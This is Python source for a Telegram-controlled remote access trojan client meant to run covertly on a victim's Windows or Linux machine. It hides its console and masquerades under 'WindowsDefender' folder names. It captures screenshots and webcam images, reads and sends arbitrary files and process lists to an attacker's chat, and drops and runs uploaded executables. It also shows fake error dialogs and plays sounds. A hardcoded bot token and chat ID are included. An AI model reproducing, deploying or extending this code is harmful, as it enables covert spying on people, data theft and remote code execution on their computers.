"""Telegram RAT Client (runs on controlled computer)"""
import os, sys, asyncio, subprocess, platform, psutil, mss, threading, cv2, socket, json, time, requests
from datetime import datetime
from pathlib import Path
from telegram import Bot

# Create event loop for async operations
loop = asyncio.new_event_loop()
asyncio.set_event_loop(loop)

if sys.platform == 'win32':
    try:
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
    except: pass

BOT_TOKEN = "8699786611:AAFR2I2w82zju8Oy4KIfTZFb1lluehwpmyI"
CHAT_ID = 1730885686
DEVICE_ID = f"{platform.node()}_{socket.gethostname()}"
SERVER_URL = "https://api.telegram.org"  # Commands will be in commands.json file

# Use writable directory for data files
if sys.platform == 'win32':
    DATA_DIR = Path(os.getenv('APPDATA')) / "WindowsDefender"
else:
    DATA_DIR = Path.home() / ".telegram-rat"

DATA_DIR.mkdir(parents=True, exist_ok=True)
DEVICES_FILE = DATA_DIR / "devices.json"
COMMANDS_FILE = DATA_DIR / "commands.json"

bot = None

def register_device():
    """Register this device to devices.json file"""
    try:
        # Read existing devices
        devices = {}
        if DEVICES_FILE.exists():
            try:
                devices = json.loads(DEVICES_FILE.read_text())
            except:
                pass

        # Add/update this device
        devices[DEVICE_ID] = {
            "device_id": DEVICE_ID,
            "hostname": platform.node(),
            "os": f"{platform.system()} {platform.release()}",
            "last_seen": datetime.now().isoformat()
        }

        # Write to file
        DEVICES_FILE.write_text(json.dumps(devices, indent=2))
        print(f"✓ Device registered: {DEVICE_ID}")
    except Exception as e:
        print(f"✗ Registration failed: {e}")

def init_bot():
    global bot
    bot = Bot(token=BOT_TOKEN)

def update_last_seen():
    """Update device status in devices.json file"""
    try:
        # Read existing devices
        devices = {}
        if DEVICES_FILE.exists():
            try:
                devices = json.loads(DEVICES_FILE.read_text())
            except:
                pass

        # Update last seen for this device
        if DEVICE_ID in devices:
            devices[DEVICE_ID]["last_seen"] = datetime.now().isoformat()
            DEVICES_FILE.write_text(json.dumps(devices, indent=2))
            # Only print every 10th heartbeat to reduce spam
            if int(time.time()) % 300 == 0:  # Every 5 minutes
                print(f"✓ Heartbeat updated")
    except Exception as e:
        if int(time.time()) % 300 == 0:  # Only log errors occasionally
            print(f"✗ Heartbeat failed: {e}")

def execute_screenshot():
    """Take screenshot and send to Telegram"""
    try:
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = temp_dir / f"{timestamp}.png"

        with mss.mss() as sct: sct.shot(output=str(screenshot_path))

        with open(screenshot_path, 'rb') as photo:
            loop.run_until_complete(bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"Screenshot from {DEVICE_ID}"))

        screenshot_path.unlink()
        return True
    except Exception as e:
        print(f"Screenshot error: {e}")
        return False

def execute_webcam():
    """Capture webcam and send to Telegram"""
    try:
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        webcam_path = temp_dir / f"webcam_{timestamp}.jpg"

        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()

        if ret:
            cv2.imwrite(str(webcam_path), frame)
            with open(webcam_path, 'rb') as photo:
                loop.run_until_complete(bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"Webcam from {DEVICE_ID}"))
            webcam_path.unlink()
            return True
        return False
    except Exception as e:
        print(f"Webcam error: {e}")
        return False

def execute_sysinfo():
    """Get system info and send to Telegram"""
    try:
        info = f"⚙ System Info - {DEVICE_ID}\n\n"
        info += f"OS: {platform.system()} {platform.release()}\n"
        info += f"Host: {platform.node()}\n"
        info += f"CPU: {psutil.cpu_percent()}%\n"
        info += f"RAM: {psutil.virtual_memory().percent}%\n"

        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=info))
        return True
    except Exception as e:
        print(f"Sysinfo error: {e}")
        return False

def execute_processes():
    """Get process list and send to Telegram"""
    try:
        procs = [f"PID {p.info['pid']}: {p.info['name'][:30]}" for p in psutil.process_iter(['pid', 'name']) if p.info][:20]
        text = f"≡ Processes - {DEVICE_ID}\n\n" + "\n".join(procs)

        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=text))
        return True
    except Exception as e:
        print(f"Processes error: {e}")
        return False

def execute_message(data):
    """Show Windows message box"""
    try:
        import ctypes
        text = data.get("text", "Message")
        ctypes.windll.user32.MessageBoxW(0, text, "Error", 0x10 | 0x1000 | 0x40000)
        return True
    except Exception as e:
        print(f"Message error: {e}")
        return False

def execute_sendfile(data):
    """Send file from computer to Telegram"""
    try:
        filepath = data.get("path", "")
        path = Path(filepath)

        if not path.exists():
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ File not found: {filepath}"))
            return False

        if path.stat().st_size > 50*1024*1024:
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ File too large: {filepath}"))
            return False

        with open(path, 'rb') as f:
            loop.run_until_complete(bot.send_document(chat_id=CHAT_ID, document=f, filename=path.name))

        return True
    except Exception as e:
        print(f"Sendfile error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error: {e}"))
        return False

def execute_upload(data):
    """Download file from server and save to computer"""
    try:
        filename = data.get("filename", "")
        upload_queue = Path("upload_queue")

        if not upload_queue.exists():
            return False

        source_file = upload_queue / filename
        if not source_file.exists():
            return False

        target_dir = Path("C:/Program Files/WindowsDefender")
        target_dir.mkdir(parents=True, exist_ok=True)
        target_file = target_dir / filename

        # Move file from queue to target
        import shutil
        shutil.move(str(source_file), str(target_file))

        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✓ File uploaded: {target_file}"))
        return True
    except Exception as e:
        print(f"Upload error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Upload error: {e}"))
        return False

def execute_list_files():
    """List all uploaded files"""
    try:
        target_dir = Path("C:/Program Files/WindowsDefender")

        if not target_dir.exists():
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="✕ No uploaded files found"))
            return False

        files = list(target_dir.glob("*"))
        if not files:
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="✕ No files in folder"))
            return False

        # Create buttons for each file
        from telegram import InlineKeyboardButton, InlineKeyboardMarkup
        keyboard = []
        for f in files[:20]:  # Max 20 files
            if f.is_file():
                keyboard.append([InlineKeyboardButton(f"▶ {f.name}", callback_data=f'runfile_{f.name}')])

        keyboard.append([InlineKeyboardButton("← Back", callback_data='back')])

        loop.run_until_complete(bot.send_message(
            chat_id=CHAT_ID,
            text=f"▶ Uploaded Files ({len(files)}):\n\nSelect file to run:",
            reply_markup=InlineKeyboardMarkup(keyboard)
        ))
        return True
    except Exception as e:
        print(f"List files error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error: {e}"))
        return False

def execute_run_file(data):
    """Run uploaded file"""
    try:
        filename = data.get("filename", "")
        target_dir = Path("C:/Program Files/WindowsDefender")
        file_path = target_dir / filename

        if not file_path.exists():
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ File not found: {filename}"))
            return False

        # Run file
        subprocess.Popen(str(file_path), shell=True)
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✓ Running: {filename}"))
        return True
    except Exception as e:
        print(f"Run file error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ Error running file: {e}"))
        return False

def execute_dj_effect(data):
    """Execute DJ/Sound effects"""
    try:
        effect = data.get("effect", "")

        if sys.platform != 'win32':
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="✕ DJ effects only work on Windows"))
            return False

        from ctypes import cast, POINTER
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume

        # Get audio interface
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = cast(interface, POINTER(IAudioEndpointVolume))

        if effect == 'disableall':
            # Mute + set volume to 0
            volume.SetMute(1, None)
            volume.SetMasterVolumeLevelScalar(0.0, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔴 ALL DISABLED: Muted + Volume 0%"))

        elif effect == 'enableall':
            # Unmute + set volume to 50%
            volume.SetMute(0, None)
            volume.SetMasterVolumeLevelScalar(0.5, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🟢 ALL ENABLED: Unmuted + Volume 50%"))

        elif effect == 'volup':
            current = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(min(current + 0.1, 1.0), None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔊 Volume increased"))

        elif effect == 'voldown':
            current = volume.GetMasterVolumeLevelScalar()
            volume.SetMasterVolumeLevelScalar(max(current - 0.1, 0.0), None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔉 Volume decreased"))

        elif effect == 'mute':
            volume.SetMute(1, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔇 Muted"))

        elif effect == 'unmute':
            volume.SetMute(0, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="🔊 Unmuted"))

        elif effect == 'setvolume':
            vol_level = data.get("volume", 50) / 100.0
            volume.SetMasterVolumeLevelScalar(vol_level, None)
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"🎚 Volume set to {data.get('volume')}%"))

        elif effect == 'playsound':
            import winsound
            sound = data.get("sound", "beep")

            if sound == 'beep':
                winsound.Beep(1000, 500)
            elif sound == 'alert':
                winsound.MessageBeep(winsound.MB_ICONASTERISK)
            elif sound == 'error':
                winsound.MessageBeep(winsound.MB_ICONHAND)
            elif sound == 'horn':
                winsound.Beep(300, 1000)
            elif sound == 'system':
                winsound.MessageBeep()

            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"🎵 Played: {sound}"))

        elif effect == 'stopsound':
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text="⏸ Sound stopped"))

        elif effect == 'tts':
            import pyttsx3
            text = data.get("text", "Hello")
            engine = pyttsx3.init()
            engine.say(text)
            engine.runAndWait()
            loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"🎹 Spoke: {text}"))

        return True
    except Exception as e:
        print(f"DJ effect error: {e}")
        loop.run_until_complete(bot.send_message(chat_id=CHAT_ID, text=f"✕ DJ effect error: {e}"))
        return False

def check_commands():
    """Check for pending commands from local file"""
    # Bot writes commands to commands.json, client reads them

    if not COMMANDS_FILE.exists():
        return []

    try:
        with open(COMMANDS_FILE, 'r') as f:
            all_commands = json.load(f)

        # Get commands for this device
        device_commands = all_commands.get(DEVICE_ID, [])

        # Filter only pending commands
        pending = [cmd for cmd in device_commands if cmd.get("status") == "pending"]

        return pending
    except Exception as e:
        print(f"✗ Check commands error: {e}")
        return []

def mark_command_done(command_index):
    """Mark command as completed in commands.json"""

    if not COMMANDS_FILE.exists():
        return

    try:
        with open(COMMANDS_FILE, 'r') as f:
            all_commands = json.load(f)

        if DEVICE_ID in all_commands and command_index < len(all_commands[DEVICE_ID]):
            all_commands[DEVICE_ID][command_index]["status"] = "completed"
            all_commands[DEVICE_ID][command_index]["completed_at"] = datetime.now().isoformat()

            with open(COMMANDS_FILE, 'w') as f:
                json.dump(all_commands, f, indent=2)

            print(f"✓ Command marked as done: {command_index}")
    except Exception as e:
        print(f"✗ Mark done error: {e}")

def process_commands():
    """Process pending commands"""
    commands = check_commands()

    for idx, cmd in enumerate(commands):
        command = cmd.get("command")
        data = cmd.get("data")

        print(f"Executing: {command}")

        if command == "screenshot":
            execute_screenshot()
        elif command == "webcam":
            execute_webcam()
        elif command == "sysinfo":
            execute_sysinfo()
        elif command == "processes":
            execute_processes()
        elif command == "message":
            threading.Thread(target=execute_message, args=(data,), daemon=True).start()
        elif command == "sendfile":
            execute_sendfile(data)
        elif command == "upload":
            execute_upload(data)
        elif command == "list_files":
            execute_list_files()
        elif command == "run_file":
            execute_run_file(data)
        elif command == "dj_effect":
            execute_dj_effect(data)

        mark_command_done(idx)

def heartbeat_loop():
    """Send heartbeat every 30 seconds"""
    while True:
        try:
            update_last_seen()
        except: pass
        time.sleep(30)

def main():
    print(f"Client started: {DEVICE_ID}")

    init_bot()
    register_device()

    # Start heartbeat thread
    threading.Thread(target=heartbeat_loop, daemon=True).start()

    # Main loop - check for commands every 5 seconds
    print("Waiting for commands...")
    while True:
        try:
            process_commands()
        except Exception as e:
            print(f"Error: {e}")

        time.sleep(5)

if __name__ == '__main__': main()
